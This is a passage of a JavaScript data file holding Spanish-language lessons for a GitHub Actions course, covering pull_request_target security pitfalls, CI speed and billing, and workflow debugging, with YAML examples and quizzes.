        term: "pull_request_target",
        definition: "un evento de PR que corre con el código y los permisos de tu rama principal, con secretos y token de escritura, incluso para PRs de forks.",
      },
      {
        type: "p",
        text: "Existe para tareas como etiquetar o comentar PRs de forks, que necesitan permisos pero no ejecutan código del PR. El desastre ocurre cuando además haces checkout del código del PR y lo ejecutas: instalar dependencias, correr tests o un build. Ese código lo escribió el atacante, y corre con tus secretos.",
      },
      {
        type: "compare",
        caption: "Los dos eventos de pull request",
        columns: ["pull_request", "pull_request_target"],
        rows: [
          { label: "Código que corre", values: ["El del PR", "El de tu rama principal"] },
          { label: "Secretos en PRs de forks", values: ["No", "Sí"] },
          { label: "Token", values: ["Lectura en forks", "Puede tener escritura"] },
          { label: "Para qué", values: ["Tests del PR", "Etiquetar o comentar, sin ejecutar el PR"] },
        ],
      },
      {
        type: "callout",
        tone: "warning",
        text: "Regla práctica: con `pull_request_target`, nunca hagas checkout del código del PR (`ref: github.event.pull_request.head.sha`) ni lo ejecutes. Para correr tests, usa `pull_request`, que no recibe secretos en forks. La v7 de `actions/checkout` ya bloquea el checkout de PRs de forks en `pull_request_target`, pero no te apoyes solo en eso: otras acciones o un `git fetch` manual no lo bloquean.",
      },
      {
        type: "try",
        prompt: "Un workflow usa `pull_request_target`, `permissions: write-all`, hace checkout del head del PR, corre `npm install` y muestra el título con `${{ }}` dentro de un `run`. Lista lo que cambiarías.",
        answer: "1) Usar `pull_request`. 2) `permissions: contents: read`. 3) Checkout sin `ref` al head del PR y con `persist-credentials: false`. 4) `npm ci` en lugar de `npm install`. 5) Pasar el título por `env`. Y fijar por SHA cualquier acción de terceros.",
      },
      {
        type: "check",
        question: "Quieres agregar automáticamente la etiqueta «externo» a los PRs que vienen de forks. Solo usa la API de GitHub, sin ejecutar el código del PR. ¿Qué evento usas?",
        options: [
          "`pull_request_target`, sin checkout del código del PR y con permiso solo para PRs.",
          "`pull_request_target` con checkout del PR, para leer sus archivos.",
          "`push`.",
        ],
        answer: 0,
        explanation: "Es el caso de uso legítimo: necesitas escritura en PRs de forks y no ejecutas nada del PR. Agregar el checkout del PR lo convertiría en un pwn request.",
      },
      {
        type: "p",
        text: "No tienes que revisar todo a ojo. `actionlint` y `zizmor` detectan estos patrones en tus workflows, y el code scanning de GitHub también analiza workflows. Córrelos en el CI y protege la carpeta `.github/workflows/` con CODEOWNERS para que cada cambio al pipeline lo revise alguien con criterio.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Tu pipeline ya es seguro. Falta que sea rápido y barato: en la próxima lección vas a medir dónde se va el tiempo y a recortarlo sin gastar más minutos.",
      },
    ],
    keyTakeaways: [
      "`${{ }}` se pega como texto en el script: los datos ajenos dentro de `run` permiten inyección.",
      "Pasa títulos, ramas, comentarios y mensajes por `env` y úsalos entre comillas.",
      "`pull_request_target` tiene secretos y escritura: nunca ejecutes el código del PR con él.",
      "Revisa tus workflows con `actionlint` o `zizmor`, y protege `.github/workflows/` con CODEOWNERS.",
    ],
    practice: ["github-actions-corregir-workflow-inseguro"],
  },
  {
    slug: "github-actions-rendimiento-y-costo",
    title: "Rendimiento y costo: un CI rápido y barato",
    summary: "Mide dónde se va el tiempo de tu pipeline y recórtalo con filtros, cancelación, sharding y caché, sin inflar los minutos facturados.",
    skillId: "github-actions",
    level: "avanzado",
    minutes: 7,
    module: "En producción",
    objective: "medir dónde se va el tiempo de un pipeline y recortarlo sin inflar los minutos facturados.",
    blocks: [
      {
        type: "p",
        text: "Tu CI tarda 25 minutos. Cada desarrollador espera, cambia de tarea y vuelve sin recordar en qué estaba. Además, la factura de minutos subió el último mes. Antes de cambiar nada, hay que saber dónde se va el tiempo.",
      },
      {
        type: "term",
        term: "Minutos facturados",
        definition: "lo que GitHub cobra en repositorios privados: el tiempo de cada job, redondeado al minuto siguiente y multiplicado según el tipo de runner.",
      },
      {
        type: "callout",
        tone: "info",
        text: "En repositorios privados, cada plan incluye minutos por mes. Los runners de Windows y, sobre todo, de macOS consumen varias veces más que los de Linux. Los precios cambian: revisa la página de facturación de GitHub antes de decidir.",
      },
      { type: "h2", text: "Mide primero" },
      {
        type: "p",
        text: "Abre un run y mira la duración de cada job y de cada paso. Busca lo de siempre: instalaciones lentas, tests que corren en serie, jobs que no hacían falta y runs repetidos. En las organizaciones, la sección de métricas de Actions muestra qué workflows consumen más.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Es como ahorrar en casa. No apagas la luz del pasillo si lo que gasta es el aire acondicionado. Primero miras la factura por aparato y después decides. En un CI, la factura por aparato es la duración de cada job y cada paso.",
      },
      { type: "h2", text: "No ejecutes lo que no hace falta" },
      {
        type: "code",
        lang: "yaml",
        code: `on:
  pull_request:
    paths-ignore: ["docs/**", "**.md"]
concurrency:
  group: ci-\${{ github.workflow }}-\${{ github.event.pull_request.number }}
  cancel-in-progress: true
jobs:
  e2e:
    if: \${{ !github.event.pull_request.draft }}
    runs-on: ubuntu-latest
    timeout-minutes: 20
    strategy:
      matrix: { shard: [1, 2, 3, 4] }
    steps:
      - run: npx playwright test --shard=\${{ matrix.shard }}/4`,
        caption: "Sin docs, cancelando runs viejos, sin borradores y con los E2E repartidos en 4 partes. (Faltan checkout e instalación, abreviados.)",
      },
      {
        type: "term",
        term: "Sharding",
        definition: "repartir una suite de tests en varias partes que corren en paralelo, cada una en su propio job.",
      },
      {
        type: "compare",
        caption: "Qué ahorra cada técnica",
        columns: ["Ahorra espera", "Ahorra minutos"],
        rows: [
          { label: "Filtros de rutas y borradores", values: ["Sí", "Sí"] },
          { label: "Cancelar runs viejos", values: ["Sí", "Sí"] },
          { label: "Caché de dependencias", values: ["Sí", "Sí"] },
          { label: "Sharding en paralelo", values: ["Sí, mucho", "No: puede aumentarlos"] },
          { label: "timeout-minutes", values: ["No", "Sí, si algo se cuelga"] },
        ],
      },
      {
        type: "check",
        question: "Repartes 20 minutos de tests en 4 shards de 5 minutos. Cada shard tarda además 2 minutos en checkout e instalación. ¿Qué pasa con la espera y con los minutos facturados?",
        options: [
          "La espera baja a unos 7 minutos, pero los facturados suben a unos 28.",
          "Las dos cosas bajan a la cuarta parte, porque cada shard corre un cuarto.",
          "Nada cambia: los minutos y la espera son los mismos.",
        ],
        answer: 0,
        explanation: "Cada shard repite la preparación: 4 × (5 + 2) = 28 minutos facturados, frente a 22 en un solo job. A cambio, el equipo espera 7 minutos en lugar de 22. Es un intercambio, no un ahorro gratis.",
      },
      { type: "h2", text: "Hacer cada job más rápido" },
      {
        type: "list",
        items: [
          "Caché de dependencias con `setup-*` y de builds incrementales con tu herramienta de build.",
          "Ordena con `needs`: lo rápido (lint, tipos) primero; si falla, no gastas en lo lento.",
          "Para imágenes de Docker, usa la caché de capas de GitHub con `docker/build-push-action`.",
          "Baja `retention-days` de artefactos: el almacenamiento también se paga.",
        ],
      },
      {
        type: "callout",
        tone: "tip",
        text: "Agrupa pasos cortos en un mismo job en lugar de separarlos. Tres jobs de 20 segundos se facturan como tres minutos; un job con los tres pasos, como uno.",
      },
      {
        type: "try",
        prompt: "Un CI corre lint (1 min), tests (6 min) y E2E en macOS (15 min) en cada push a cualquier rama, incluso si solo cambió el README. Propón tres cambios y di qué ahorra cada uno.",
        answer: "1) Limitar `push` a `main` y usar `pull_request` con `paths-ignore` para documentación: menos runs. 2) `concurrency` con cancelación en PRs: no se pagan runs obsoletos. 3) Mover los E2E a Linux, si no prueban algo propio de macOS, o correrlos solo en `main`: macOS consume mucho más por minuto.",
      },
      {
        type: "check",
        question: "Tu pipeline tiene tres jobs de 20 segundos cada uno: formato, lint y revisión de tipos. ¿Qué cambio reduce los minutos facturados?",
        options: [
          "Pasarlos a runners de macOS, que son más rápidos y terminan cada job en menos segundos.",
          "Juntarlos como tres pasos de un mismo job: cada job se redondea al minuto siguiente.",
          "Agregarles una matriz para que corran en paralelo y terminen antes.",
        ],
        answer: 1,
        explanation: "Tres jobs se facturan como tres minutos aunque cada uno dure 20 segundos. Un solo job con los tres pasos se factura como uno, y además hace checkout e instalación una sola vez.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Un CI rápido sirve de poco si nadie entiende por qué falla. En la última lección vas a armar un método para depurar workflows y a repasar los errores más comunes.",
      },
    ],
    keyTakeaways: [
      "Mide la duración de cada job y paso antes de optimizar.",
      "Filtros, cancelación de runs viejos y caché ahorran espera y minutos a la vez.",
      "El sharding reduce la espera, pero puede aumentar los minutos facturados.",
      "macOS y Windows consumen más que Linux: úsalos solo donde aportan.",
    ],
  },
  {
    slug: "github-actions-depurar-y-errores-comunes",
    title: "Depurar workflows y errores comunes",
    summary: "Un método para depurar un workflow que falla: logs de depuración, inspeccionar contextos, actionlint, act y los errores más frecuentes.",
    skillId: "github-actions",
    level: "avanzado",
    minutes: 7,
    module: "En producción",
    objective: "seguir un método para depurar un workflow que falla y reconocer los errores más frecuentes.",
    blocks: [
      {
        type: "p",
        text: "El workflow falla, el log dice poco y el paso funciona perfecto en tu computadora. Haces un cambio, push, esperas cinco minutos, rojo otra vez. Depurar a ciegas así cansa. Con un método, la mayoría de los fallos se resuelven en pocos intentos.",
      },
      {
        type: "diagram",
        caption: "Un método para depurar: de lo que dice el log a lo que el runner realmente ve.",
        layout: "flow",
        nodes: [
          { label: "Leer el error", sub: "últimas líneas del paso" },
          { label: "Validar el YAML", sub: "actionlint" },
          { label: "Ver los datos", sub: "contextos y variables", highlight: true },
          { label: "Logs de depuración", sub: "re-run con debug" },
          { label: "Reproducir", sub: "en local o en una rama" },
        ],
      },
      { type: "h2", text: "Ver lo que el runner ve" },
      {
        type: "p",
        text: "Muchos fallos vienen de suponer un valor: que `github.ref` era `main`, que un input llegaba como booleano o que una carpeta existía. Imprime los datos que usas, de forma controlada y nunca con secretos.",
      },
      {
        type: "code",
        lang: "yaml",
        code: `- name: Ver datos del evento (sin secretos)
  env:
    EVENTO: \${{ toJSON(github.event) }}
  run: |
    echo "$EVENTO" | jq '{action, number, rama: .pull_request.head.ref}'
    echo "ref=$GITHUB_REF  evento=$GITHUB_EVENT_NAME"
    ls -la
- name: Resumen
  if: \${{ !cancelled() }}
  run: echo "### Tests terminados en $SECONDS s" >> "$GITHUB_STEP_SUMMARY"`,
        caption: "toJSON convierte un contexto en texto; jq muestra solo los campos que te interesan.",
      },
      {
        type: "term",
        term: "Logs de depuración",
        definition: "un modo en que GitHub muestra mucho más detalle de cada paso. Se activa al relanzar con «Enable debug logging» o con la variable `ACTIONS_STEP_DEBUG` en `true`.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Es como ir al médico. No adivina con un «me duele»: te toma la temperatura y te pide análisis. Imprimir contextos y activar los logs de depuración son los análisis de tu workflow.",
      },
      {
        type: "check",
        question: "Un step con `if: inputs.publicar` corre incluso cuando eliges `false` en el formulario manual. ¿Cuál es el primer paso para confirmar qué pasa?",
        options: [
          "Borrar el workflow y escribirlo de nuevo desde cero, por si quedó algún error de sangría.",
          "Imprimir el valor que llega, por ejemplo con `echo \"${{ inputs.publicar }}\"`, y ver si llega como texto.",
          "Cambiar a otro runner, porque algunos interpretan los booleanos de forma distinta.",
        ],
        answer: 1,
        explanation: "Ver el valor real es lo primero. Si llega como texto `'false'`, cuenta como verdadero; la solución es comparar explícitamente, `inputs.publicar == 'true'`.",
      },
      { type: "h2", text: "Iterar más rápido" },
      {
        type: "list",
        items: [
          "`actionlint` en tu editor o en el CI encuentra errores de sintaxis y expresiones antes del push.",
          "`act` ejecuta workflows en tu computadora con Docker; sirve para iterar, aunque no es idéntico al runner real.",
          "Mantén la lógica en scripts del proyecto (`npm run ci`, `make test`), que puedes correr igual en local.",
          "Anotaciones como `echo \"::error file=app.ts,line=10::mensaje\"` muestran el error sobre el diff del PR.",
        ],
      },
      { type: "h2", text: "Los errores más comunes" },
      {
        type: "compare",
        caption: "Síntoma, causa probable y arreglo",
        columns: ["Causa probable", "Arreglo"],
        rows: [
          { label: "«Invalid workflow file»", values: ["Sangría o tipo de YAML", "actionlint y comillas en versiones"] },
          { label: "No encuentra package.json", values: ["Falta checkout", "actions/checkout como primer paso"] },
          { label: "El workflow no corre", values: ["Filtros de branches o paths", "Revisa on y los archivos tocados"] },
          { label: "Secreto vacío en un PR", values: ["El PR viene de un fork", "Tests sin secretos en PRs"] },
          { label: "Resource not accessible by integration", values: ["Faltan permisos del token", "Agrega el permiso al job"] },
        ],
      },
      {
        type: "callout",
        tone: "warning",
        text: "Los tests inestables, que pasan o fallan al azar, son el peor enemigo de un CI. Provocan relanzamientos, desconfianza y, al final, que el equipo ignore los checks rojos. Identifícalos, sepáralos mientras los arreglas y no los escondas con reintentos infinitos.",
      },
      {
        type: "try",
        prompt: "Un workflow con `on: push` y `branches: [main]` no corre cuando subes cambios a tu rama `feature/login`. Un compañero dice que GitHub Actions está caído. ¿Qué le respondes?",
        answer: "Que está funcionando como se configuró: el filtro `branches: [main]` hace que solo corra con pushes a `main`. Para probar tu rama, abre un PR (si el workflow tiene `pull_request`) o agrega la rama al filtro. Antes de culpar a GitHub, revisa `on` y sus filtros.",
      },
      {
        type: "check",
        question: "Un job que comenta en el PR falla con «Resource not accessible by integration». El workflow tiene `permissions: contents: read` arriba. ¿Qué arreglas?",
        options: [
          "Crear un token personal y guardarlo como secreto.",
          "Agregar `permissions: pull-requests: write` en ese job.",
          "Poner `permissions: write-all` en el workflow para que no falte ninguno.",
        ],
        answer: 1,
        explanation: "El error indica que al `GITHUB_TOKEN` le falta un permiso. Lo correcto es darlo solo al job que lo necesita, no abrir todo el workflow.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Terminaste la ruta. Ya puedes construir un pipeline que prueba, construye y despliega con seguridad, rapidez y orden. Para seguir, practica con los ejercicios de la ruta y mira las rutas de Docker y de Docker, CI/CD y observabilidad para llevar tus imágenes a producción.",
      },
    ],
    keyTakeaways: [
      "Depura con método: lee el error, valida el YAML, mira los datos reales y activa los logs de depuración.",
      "Imprime contextos con `toJSON` y `jq`, nunca con secretos.",
      "`actionlint`, `act` y la lógica en scripts del proyecto aceleran cada intento.",
      "Los tests inestables destruyen la confianza en el CI: identifícalos y arréglalos.",
    ],
  },
];

export default lessons;
